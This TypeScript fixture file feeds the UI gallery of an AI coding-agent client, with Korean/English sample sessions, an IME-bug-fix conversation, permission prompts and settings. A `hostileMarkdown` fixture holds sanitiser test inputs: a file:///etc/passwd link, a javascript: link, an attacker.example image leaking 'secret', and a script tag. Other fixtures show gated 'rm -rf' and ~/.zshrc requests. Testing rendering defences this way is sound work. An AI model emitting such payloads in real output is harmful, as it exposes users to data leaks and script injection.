// Fixture data for the gallery: realistic sessions, conversations, requests and settings, in Korean
// and English. Times are relative to page load so "3분 전" stays true.
import type {
  AccountView,
  AttachmentChipView,
  ChatSessionView,
  DetectedRunnerView,
  Lang,
  PermissionRequestView,
  RunnerOption,
  SessionSummary,
  TimelineItem,
  ToastView,
  WorkspaceFolderView,
} from '../src'

export const NOW = Date.now()
const min = (n: number) => NOW - n * 60_000

const L = <T,>(lang: Lang, ko: T, en: T) => (lang === 'ko' ? ko : en)

export const runners: RunnerOption[] = [
  { id: 'r-claude', name: 'Claude Code (개인)', models: ['opus', 'sonnet', 'haiku'], protocol: 'stream-json' },
  { id: 'r-claude-work', name: 'Claude Code (회사)', models: ['opus', 'sonnet'], protocol: 'stream-json' },
  { id: 'r-codex', name: 'Codex', models: ['gpt-5-codex', 'gpt-5'], protocol: 'app-server' },
  { id: 'r-ollama', name: 'Ollama', models: ['qwen3:14b', 'llama3.3'], protocol: null },
]

export function sessions(lang: Lang): SessionSummary[] {
  return [
    { id: 's1', title: L(lang, '로그인 화면 한글 입력 버그 고치기', 'Fix Korean input bug on the sign-in screen'), status: 'running', createdAt: min(14), lastActivityAt: min(0.5), pendingPermissions: 1, runnerName: 'Claude Code (개인)', model: 'opus', folderLabel: 'my-repo', permissionMode: 'acceptEdits' },
    { id: 's2', title: L(lang, '세션 저장소 테스트 옮기기', 'Port the session store tests'), status: 'running', createdAt: min(32), lastActivityAt: min(1), pendingPermissions: 0, runnerName: 'Codex', model: 'gpt-5-codex', folderLabel: 'my-repo' },
    { id: 's3', context: { kind: 'doc', id: 'd-12', title: L(lang, '문서: 출시 전 점검 목록', 'Doc: pre-release checklist') }, status: 'idle', createdAt: min(95), lastActivityAt: min(40), pendingPermissions: 0, runnerName: 'Claude Code (회사)', model: 'sonnet' },
    { id: 's4', title: L(lang, '아주 긴 제목이 들어간 세션 — 목록에서 말줄임이 제대로 되는지, 메타 줄과 버튼이 겹치지 않는지 확인하기 위한 것', 'A session with a very long title — to check ellipsis in the list and that the meta line never runs into the buttons'), status: 'idle', createdAt: min(200), lastActivityAt: min(180), pendingPermissions: 0, runnerName: 'Ollama', model: 'qwen3:14b', folderLabel: 'docs-site' },
    { id: 's5', title: L(lang, '의존성 감사', 'Dependency audit'), status: 'exited', createdAt: min(60 * 26), lastActivityAt: min(60 * 25), pendingPermissions: 0, runnerName: 'Claude Code (개인)', model: 'opus', resumable: true },
    { id: 's6', status: 'failed', createdAt: min(60 * 50), lastActivityAt: min(60 * 49), pendingPermissions: 0, runnerName: 'Codex', model: 'gpt-5' },
  ]
}

export const chatSession = (lang: Lang, over: Partial<ChatSessionView> = {}): ChatSessionView => ({
  id: 's1',
  title: L(lang, '로그인 화면 한글 입력 버그 고치기', 'Fix Korean input bug on the sign-in screen'),
  status: 'idle',
  protocol: 'stream-json',
  runnerId: 'r-claude',
  model: 'opus',
  effort: 'high',
  permissionMode: 'acceptEdits',
  contextTokens: 48_200,
  contextWindow: 200_000,
  ...over,
})

export function conversation(lang: Lang): TimelineItem[] {
  return [
    { kind: 'user', key: 'u1', text: L(lang, '로그인 화면에서 한글을 입력하고 Enter 를 누르면 마지막 글자가 두 번 들어갑니다. 원인을 찾아 고쳐 주세요.', 'On the sign-in screen, typing Korean and pressing Enter doubles the last character. Find the cause and fix it.') },
    { kind: 'thinking', key: 't1', text: L(lang, 'Enter 처리기가 조합 중인 키를 거르는지부터 확인하겠습니다.', 'First check whether the Enter handler filters keys that are mid-composition.') },
    { kind: 'tool', key: 'c1', name: 'Grep', input: { pattern: 'onKeyDown', path: 'src/login' }, result: 'src/login/LoginForm.tsx:42:  onKeyDown={submitOnEnter}\nsrc/login/useSubmit.ts:8:export function submitOnEnter(e) {', resultOk: true, durationMs: 120 },
    { kind: 'tool', key: 'c2', name: 'Read', input: { file_path: 'src/login/useSubmit.ts' }, result: 'export function submitOnEnter(e: KeyboardEvent) {\n  if (e.key !== "Enter") return\n  e.preventDefault()\n  submit()\n}', resultOk: true, durationMs: 40 },
    {
      kind: 'tool',
      key: 'c3',
      name: 'Edit',
      input: {
        file_path: 'src/login/useSubmit.ts',
        old_string: 'export function submitOnEnter(e: KeyboardEvent) {\n  if (e.key !== "Enter") return\n  e.preventDefault()',
        new_string: 'export function submitOnEnter(e: KeyboardEvent) {\n  if (e.key !== "Enter") return\n  // An Enter that commits an IME composition is not a submit.\n  if (e.isComposing || e.keyCode === 229) return\n  e.preventDefault()',
      },
      result: 'The file has been updated.',
      resultOk: true,
      durationMs: 900,
    },
    { kind: 'tool', key: 'c4', name: 'Bash', input: { command: 'yarn vitest run src/login' }, result: 'FAIL src/login/useSubmit.test.ts > submits on Enter after composition\n  AssertionError: expected 0 to be 1', resultOk: false, durationMs: 4200 },
    {
      kind: 'assistant',
      key: 'a1',
      text: L(
        lang,
        '원인은 `submitOnEnter` 가 **IME 조합을 확정하는 Enter** 까지 제출로 받아들인 데 있습니다.\n\n- WebKit 은 조합 확정 Enter 에 `isComposing` 을 늦게 세우기도 해서 `keyCode === 229` 도 함께 봐야 합니다.\n- 테스트 하나가 아직 실패합니다 — 조합이 끝난 **다음** Enter 는 제출되어야 하는데, 테스트가 `compositionend` 를 보내지 않습니다.\n\n```ts\nif (e.isComposing || e.keyCode === 229) return\n```\n\n| 경우 | 결과 |\n|---|---|\n| 조합 중 Enter | 무시 |\n| 조합 끝난 뒤 Enter | 제출 |\n\n테스트를 고친 뒤 다시 돌려 보겠습니다. 참고: [KeyboardEvent.isComposing](https://developer.mozilla.org/docs/Web/API/KeyboardEvent/isComposing)',
        'The cause: `submitOnEnter` treated **the Enter that commits an IME composition** as a submit.\n\n- WebKit sometimes sets `isComposing` late on that Enter, so `keyCode === 229` has to be checked too.\n- One test still fails — the Enter **after** composition ends must submit, but the test never sends `compositionend`.\n\n```ts\nif (e.isComposing || e.keyCode === 229) return\n```\n\n| Case | Result |\n|---|---|\n| Enter while composing | ignored |\n| Enter after composing | submits |\n\nI will fix the test and run it again. See [KeyboardEvent.isComposing](https://developer.mozilla.org/docs/Web/API/KeyboardEvent/isComposing).',
      ),
    },
    { kind: 'turnEnd', key: 'e1', outcome: 'completed' },
    { kind: 'user', key: 'u2', text: L(lang, '좋아요. 테스트도 고쳐 주세요.', 'Good. Fix the test too.'), attachments: [{ name: 'composition-log.txt' }] },
  ]
}

/** The document the agent writes in `documentConversation`, whole — what a host's file read gives the panel. */
export const documentText = (lang: Lang) =>
  L(
    lang,
    '# Enter 키와 한글 입력\n\n## 개요\n\n로그인 화면에서 한글을 입력하고 Enter 를 누르면 마지막 글자가 두 번 들어갔습니다. 이 문서는 원인과 고친 방법, 확인한 경우를 적습니다.\n\n## 원인\n\n`submitOnEnter` 가 **IME 조합을 확정하는 Enter** 까지 제출로 받아들였습니다.\n\n1. 조합 중에 Enter 를 누르면 브라우저가 글자를 확정합니다\n2. 같은 키 입력이 `keydown` 으로도 옵니다\n3. 처리기가 그것을 제출로 보고, 확정된 글자가 한 번 더 들어갑니다\n\n## 고친 방법\n\n조합 중인 키 입력은 건너뜁니다. WebKit 은 `isComposing` 을 늦게 세우기도 해서 `keyCode === 229` 도 함께 봅니다.\n\n```ts\nif (e.isComposing || e.keyCode === 229) return\n```\n\n- **보이지 않게** — 조합이 끝난 다음 Enter 는 그대로 제출됩니다\n- **작게** — 처리기 한 줄만 바뀝니다\n\n## 확인한 경우\n\n| 경우 | 결과 |\n|---|---|\n| 조합 중 Enter | 무시 |\n| 조합 끝난 뒤 Enter | 제출 |\n| 영문 입력 뒤 Enter | 제출 |\n| Shift+Enter | 줄바꿈 |\n\n## 남은 일\n\n- Safari 16 에서 한 번 더 확인\n- 일본어 입력기로 같은 경우 확인\n',
    '# The Enter key and Korean input\n\n## Overview\n\nOn the sign-in screen, typing Korean and pressing Enter doubled the last character. This document records the cause, the fix, and the cases checked.\n\n## Cause\n\n`submitOnEnter` treated **the Enter that commits an IME composition** as a submit.\n\n1. Pressing Enter while composing makes the browser commit the character\n2. The same key press also arrives as a `keydown`\n3. The handler takes it for a submit, and the committed character goes in once more\n\n## The fix\n\nA key press that is mid-composition is skipped. WebKit sometimes sets `isComposing` late, so `keyCode === 229` is checked too.\n\n```ts\nif (e.isComposing || e.keyCode === 229) return\n```\n\n- **Invisible** — the Enter after composition ends still submits\n- **Small** — one line of the handler changes\n\n## Cases checked\n\n| Case | Result |\n|---|---|\n| Enter while composing | ignored |\n| Enter after composing | submits |\n| Enter after Latin text | submits |\n| Shift+Enter | line break |\n\n## Left to do\n\n- Check once more on Safari 16\n- Check the same cases with a Japanese input method\n',
  )

/** A conversation in which the agent writes a document: the card under the call, and the panel beside the conversation. */
export function documentConversation(lang: Lang): TimelineItem[] {
  const doc = documentText(lang)
  return [
    ...conversation(lang).slice(0, -1),
    { kind: 'user', key: 'u2', text: L(lang, '좋아요. 팀이 볼 수 있게 원인과 고친 방법을 짧은 문서로 정리해 주세요.', 'Good. Write the cause and the fix up as a short document for the team.') },
    { kind: 'assistant', key: 'a2', text: L(lang, '방금 고친 내용을 바탕으로 문서를 쓰겠습니다.', 'I will write it from the change we just made.') },
    { kind: 'tool', key: 'c5', name: 'Read', input: { file_path: 'docs/README.md' }, result: '# docs', resultOk: true, durationMs: 30 },
    // As the app sends it: a long argument cut to its start.
    { kind: 'tool', key: 'c6', name: 'Write', input: { file_path: 'docs/enter-key.md', content: doc.slice(0, 420) }, inputTruncated: true, result: 'File created.', resultOk: true, durationMs: 85 },
    { kind: 'assistant', key: 'a3', text: L(lang, '원인, 고친 방법, 확인한 경우를 담은 문서를 만들었습니다. 아래 문서를 열어 확인해 주세요. 더 넣을 부분이 있을까요?', 'I drafted a document covering the cause, the fix and the cases checked. Open it below to review. Anything to add?') },
    { kind: 'turnEnd', key: 'e2', outcome: 'completed', durationMs: 38_400 },
  ]
}

/**
 * A conversation in which the agent starts three sub-agents: one finished, with calls, text and a
 * result; one still running, with its newest call as its current activity; one that failed.
 */
export function subagentConversation(lang: Lang): TimelineItem[] {
  const report = L(
    lang,
    '한글 입력을 처리하는 곳은 두 군데입니다.\n\n- `useSubmit.ts` 의 `onKeyDown` — 조합 중인 Enter 를 걸러내지 않습니다\n- `Composer.tsx` — 같은 처리기를 그대로 씁니다\n\n고칠 곳은 `useSubmit.ts` 한 곳으로 충분합니다.',
    'Korean input is handled in two places.\n\n- `onKeyDown` in `useSubmit.ts` — does not filter an Enter that commits a composition\n- `Composer.tsx` — uses the same handler as it is\n\nFixing `useSubmit.ts` alone is enough.',
  )
  const read = (key: string, file: string, result = 'ok'): TimelineItem => ({ kind: 'tool', key, name: 'Read', input: { file_path: file }, result, resultOk: true, durationMs: 40 })
  return [
    { kind: 'user', key: 'u1', text: L(lang, '로그인 화면에서 한글 입력 뒤 Enter 를 누르면 글자가 두 번 들어갑니다. 원인을 찾고, 테스트 상태도 같이 봐 주세요.', 'Pressing Enter after Korean input on the sign-in screen types the last character twice. Find the cause, and check the state of the tests too.') },
    { kind: 'assistant', key: 'a1', text: L(lang, '두 가지를 나눠서 알아보겠습니다. 입력 처리부는 하위 에이전트에게 맡기고, 저는 테스트 쪽을 보겠습니다.', 'I will split this in two. A sub-agent looks at the input handling while I look at the tests.') },
    {
      kind: 'tool',
      key: 's1',
      name: 'Agent',
      subagent: true,
      input: { description: L(lang, '한글 입력 처리부 조사', 'Investigate the Korean input handling'), subagent_type: 'general-purpose', prompt: L(lang, '로그인 화면에서 Enter 로 제출하는 코드를 찾아, 조합 중인 입력을 어떻게 다루는지 알아보세요.\n파일은 고치지 말고, 찾은 곳과 원인만 짧게 보고하세요.', 'Find the code that submits with Enter on the sign-in screen and how it treats input that is mid-composition.\nDo not change any file; report only where it is and the cause, briefly.') },
      children: [
        { kind: 'assistant', key: 's1-t0', text: L(lang, '제출 처리부부터 찾습니다.', 'Starting with the submit handler.') },
        { kind: 'tool', key: 's1-c1', name: 'Grep', input: { pattern: 'onKeyDown', path: 'src/login' }, result: 'src/login/useSubmit.ts:18\nsrc/login/Composer.tsx:42', resultOk: true, durationMs: 120 },
        read('s1-c2', 'src/login/useSubmit.ts'),
        read('s1-c3', 'src/login/Composer.tsx'),
        { kind: 'tool', key: 's1-c4', name: 'Bash', input: { command: 'git log --oneline -5 -- src/login/useSubmit.ts' }, result: 'a1b2c3d fix submit on blur', resultOk: true, durationMs: 90 },
        { kind: 'assistant', key: 's1-t1', text: report },
      ],
      result: report,
      resultOk: true,
      durationMs: 18_400,
    },
    { kind: 'assistant', key: 'a2', text: L(lang, '입력 처리부 조사는 끝났습니다. 그동안 테스트를 돌려 보았습니다.', 'The input handling is done. Meanwhile I ran the tests.') },
    { kind: 'tool', key: 'c1', name: 'Bash', input: { command: 'yarn vitest run src/login' }, result: '3 passed', resultOk: true, durationMs: 4_200 },
    {
      kind: 'tool',
      key: 's2',
      name: 'Agent',
      subagent: true,
      input: { description: L(lang, '일본어 입력기에서도 같은 문제가 있는지 확인', 'Check whether a Japanese input method has the same problem'), subagent_type: 'general-purpose', prompt: L(lang, '일본어 입력기로 같은 경우를 만들어 보고, 같은 처리기가 어떻게 동작하는지 정리하세요.', 'Reproduce the same case with a Japanese input method and describe how the same handler behaves.') },
      children: [
        read('s2-c1', 'src/login/useSubmit.test.ts'),
        { kind: 'assistant', key: 's2-t0', text: L(lang, '조합 이벤트를 흉내 내는 테스트가 이미 있는지 봅니다.', 'Checking whether a test already simulates composition events.') },
        { kind: 'tool', key: 's2-c2', name: 'Grep', input: { pattern: 'compositionEnd', path: 'src' } },
      ],
    },
    { kind: 'assistant', key: 'a3', text: L(lang, '일본어 쪽은 아직 확인 중입니다. 먼저 끝난 결과부터 정리하면, 고칠 곳은 `useSubmit.ts` 하나입니다.', 'The Japanese check is still running. With what is done: the only place to change is `useSubmit.ts`.') },
    {
      kind: 'tool',
      key: 's3',
      name: 'Agent',
      subagent: true,
      input: { description: L(lang, '배포 설정 파일 읽기', 'Read the deployment settings'), subagent_type: 'general-purpose', prompt: L(lang, 'deploy/settings.yml 을 읽고 로그인 화면과 관련된 설정을 알려 주세요.', 'Read deploy/settings.yml and tell me the settings that concern the sign-in screen.') },
      children: [{ kind: 'tool', key: 's3-c1', name: 'Read', input: { file_path: 'deploy/settings.yml' }, result: 'No such file or directory', resultOk: false, durationMs: 12 }],
      result: L(lang, 'deploy/settings.yml 이 없어 읽지 못했습니다.\n작업 폴더에는 deploy 폴더 자체가 없습니다.', 'Could not read deploy/settings.yml: the file does not exist.\nThere is no deploy folder in the work folder.'),
      resultOk: false,
      durationMs: 2_100,
    },
  ]
}

/** A turn in progress: a running tool after streamed text. */
export function streamingTail(text: string): TimelineItem[] {
  return [
    { kind: 'tool', key: 'c5', name: 'Edit', input: { file_path: 'src/login/useSubmit.test.ts', old_string: "fireEvent.keyDown(input, { key: 'Enter' })", new_string: "fireEvent.compositionEnd(input)\nfireEvent.keyDown(input, { key: 'Enter' })" }, result: 'ok', resultOk: true, durationMs: 700 },
    { kind: 'assistant', key: 'a2', text, streaming: true },
    { kind: 'tool', key: 'c6', name: 'Bash', input: { command: 'yarn vitest run src/login' } },
  ]
}

export function hostileMarkdown(lang: Lang): string {
  return [
    L(lang, '### 에이전트가 쓴 위험한 Markdown', '### Hostile Markdown written by an agent'),
    '',
    L(lang, '- 일반 링크(시스템 브라우저로 열림): [example.com](https://example.com/report)', '- Ordinary link (opens in the system browser): [example.com](https://example.com/report)'),
    L(lang, '- 로컬 파일 링크(글자로만): [비밀 파일](file:///etc/passwd)', '- Local file link (text only): [secret file](file:///etc/passwd)'),
    L(lang, '- 앱 내부 스킴(글자로만): [설정](tauri://localhost/settings) · [vscode](vscode://file/x)', '- App scheme (text only): [settings](tauri://localhost/settings) · [vscode](vscode://file/x)'),
    L(lang, '- 상대 경로(글자로만): [관리](/admin)', '- Relative path (text only): [admin](/admin)'),
    '- javascript: [click](javascript:alert(1))',
    '- autolink: https://example.org/path?q=1',
    '',
    L(lang, '원격 이미지(눌러야 불러옴):', 'Remote image (loads on click):'),
    '',
    '![tracking pixel](https://attacker.example/pixel.png?leak=secret)',
    '',
    L(lang, '같은 출처 이미지(바로 그림):', 'Same-origin image (drawn directly):'),
    '',
    '![same origin](/gallery-sample.svg)',
    '',
    '<img src="https://attacker.example/raw.png"> <script>alert(1)</script>',
  ].join('\n')
}

export function permissions(lang: Lang): PermissionRequestView[] {
  return [
    {
      id: 'p1',
      toolName: 'Edit',
      title: L(lang, 'src/login/useSubmit.test.ts 편집', 'Edit src/login/useSubmit.test.ts'),
      input: {
        file_path: 'src/login/useSubmit.test.ts',
        old_string: "test('submits on Enter', () => {\n  fireEvent.keyDown(input, { key: 'Enter' })\n  expect(submit).toHaveBeenCalledTimes(1)\n})",
        new_string: "test('submits on Enter after composition', () => {\n  fireEvent.compositionStart(input)\n  fireEvent.keyDown(input, { key: 'Enter', isComposing: true })\n  fireEvent.compositionEnd(input)\n  fireEvent.keyDown(input, { key: 'Enter' })\n  expect(submit).toHaveBeenCalledTimes(1)\n})",
      },
      options: [
        { id: 'allow', label: L(lang, '허용', 'Allow'), kind: 'allow_once' },
        { id: 'allow_always', label: L(lang, '항상 허용', 'Always allow'), kind: 'allow_always' },
        { id: 'deny', label: L(lang, '거부', 'Deny'), kind: 'reject_once' },
      ],
    },
    {
      id: 'p2',
      toolName: 'Bash',
      title: L(lang, '테스트 실행', 'Run the tests'),
      input: { command: 'yarn vitest run src/login --reporter=verbose', description: L(lang, '로그인 테스트만 실행', 'Run only the login tests'), timeout: 120000 },
      options: [
        { id: 'allow', label: L(lang, '허용', 'Allow'), kind: 'allow_once' },
        { id: 'deny', label: L(lang, '거부', 'Deny'), kind: 'reject_once' },
      ],
    },
  ]
}

export function questions(lang: Lang): PermissionRequestView[] {
  return [
    {
      id: 'q1',
      toolName: 'AskUserQuestion',
      options: [],
      questions: [
        {
          header: L(lang, '범위', 'Scope'),
          question: L(lang, '조합 입력 처리를 어디까지 고칠까요?', 'How far should the composition fix go?'),
          options: [
            { label: L(lang, '로그인 화면만', 'Sign-in screen only'), description: L(lang, '가장 작은 변경', 'Smallest change') },
            { label: L(lang, '모든 입력창', 'Every input'), description: L(lang, '공용 훅으로 옮김', 'Move it into a shared hook') },
          ],
        },
        {
          header: L(lang, '테스트', 'Tests'),
          question: L(lang, 'WebKit 시험도 추가할까요?', 'Add a WebKit test as well?'),
          options: [{ label: L(lang, '예', 'Yes') }, { label: L(lang, '아니요', 'No') }],
        },
      ],
    },
  ]
}

export function blockedPermissions(lang: Lang): PermissionRequestView[] {
  return [
    { id: 'x1', toolName: 'Bash', title: 'rm -rf build/', text: L(lang, '빌드 폴더를 지웁니다.', 'Deletes the build folder.'), options: [{ id: 'allow', label: L(lang, '허용', 'Allow') }, { id: 'deny', label: L(lang, '거부', 'Deny'), kind: 'reject_once' }], expiresAtMs: NOW - 1000 },
    { id: 'x2', toolName: 'Write', title: '~/.zshrc', text: L(lang, '셸 설정 파일을 바꿉니다.', 'Changes the shell profile.'), options: [{ id: 'allow', label: L(lang, '허용', 'Allow') }], native: true },
  ]
}

export const unifiedDiff = `diff --git a/src/login/useSubmit.ts b/src/login/useSubmit.ts
index 3b18e51..a9c2f4d 100644
--- a/src/login/useSubmit.ts
+++ b/src/login/useSubmit.ts
@@ -1,6 +1,7 @@
 export function submitOnEnter(e: KeyboardEvent) {
   if (e.key !== "Enter") return
+  // An Enter that commits an IME composition is not a submit.
+  if (e.isComposing || e.keyCode === 229) return
   e.preventDefault()
   submit()
 }
-
\\ No newline at end of file
`

export function attachments(): AttachmentChipView[] {
  return [
    { key: 'f1', name: 'screenshot-login.png', size: 182_000, sent: 182_000, state: 'ready', preview: '/gallery-sample.svg' },
    { key: 'f2', name: 'composition-log.txt', size: 4_100_000, sent: 1_500_000, state: 'uploading' },
    { key: 'f3', name: 'huge-trace.json', size: 40_000_000, sent: 0, state: 'failed', error: 'over 25MB' },
  ]
}

export function accounts(lang: Lang): AccountView[] {
  return [
    { id: 'r-claude', provider: 'claude', kind: 'cli', label: 'Claude Code (개인)', billing: 'subscription', endpoint: 'claude', models: ['opus', 'sonnet', 'haiku'], envCount: 1, protocol: 'stream-json', test: { state: 'done', ok: true, detail: L(lang, '응답 1.2초 · claude 2.1.4', 'Replied in 1.2s · claude 2.1.4') } },
    { id: 'r-claude-work', provider: 'claude', kind: 'cli', label: 'Claude Code (회사)', billing: 'subscription', endpoint: 'claude', models: ['opus', 'sonnet'], envCount: 2, protocol: 'stream-json' },
    { id: 'r-anthropic', provider: 'anthropic', kind: 'http', label: 'Anthropic API', billing: 'metered', endpoint: 'https://api.anthropic.com', models: ['claude-sonnet-5-5', 'claude-haiku-5-5'], hasCredential: true, test: { state: 'testing' } },
    { id: 'r-ollama', provider: 'ollama', kind: 'http', label: 'Ollama', billing: 'local', endpoint: 'http://localhost:11434/v1', models: ['qwen3:14b', 'llama3.3'], test: { state: 'done', ok: false, detail: L(lang, '연결할 수 없습니다: ECONNREFUSED 127.0.0.1:11434', 'Could not connect: ECONNREFUSED 127.0.0.1:11434') } },
  ]
}

export const detected: DetectedRunnerView[] = [
  { key: 'codex', kind: 'cli', provider: 'codex', name: 'Codex CLI', version: 'codex-cli 0.58.0' },
  { key: 'gemini', kind: 'cli', provider: 'gemini', name: 'Gemini CLI', version: '0.21.0' },
  { key: 'lmstudio', kind: 'http', provider: 'lmstudio', name: 'LM Studio', baseUrl: 'http://localhost:1234/v1', models: ['qwen3-coder-30b'] },
  { key: 'claude', kind: 'cli', provider: 'claude', name: 'Claude Code', version: '2.1.4', registered: true },
]

export function folders(lang: Lang): WorkspaceFolderView[] {
  return [
    { id: 'wks_1', key: 'my-repo', label: 'my-repo', hasRoot: true, defaultAccountId: 'r-claude', defaultModel: 'opus', extraPrompt: 'TypeScript strict. No new dependencies.' },
    { id: 'wks_2', key: 'docs-site', label: 'docs-site', hasRoot: true },
    { id: 'wks_3', key: 'old-prototype', label: L(lang, '예전-시제품', 'old-prototype'), hasRoot: false },
  ]
}

export function toasts(lang: Lang): ToastView[] {
  return [
    { id: 't1', source: 'session', title: L(lang, '에이전트 작업 완료', 'Agent work finished'), body: L(lang, '세션 저장소 테스트 옮기기', 'Port the session store tests'), hasAction: true },
    { id: 't2', source: 'session', title: L(lang, '에이전트가 승인을 기다립니다', 'The agent is waiting for approval'), body: 'Edit src/login/useSubmit.test.ts', asks: true, hasAction: true },
    { id: 't3', source: 'session', title: L(lang, '에이전트 실행 실패', 'Agent run failed'), body: L(lang, 'claude 가 종료 코드 1 로 끝났습니다', 'claude exited with code 1'), failed: true, hasAction: true },
  ]
}
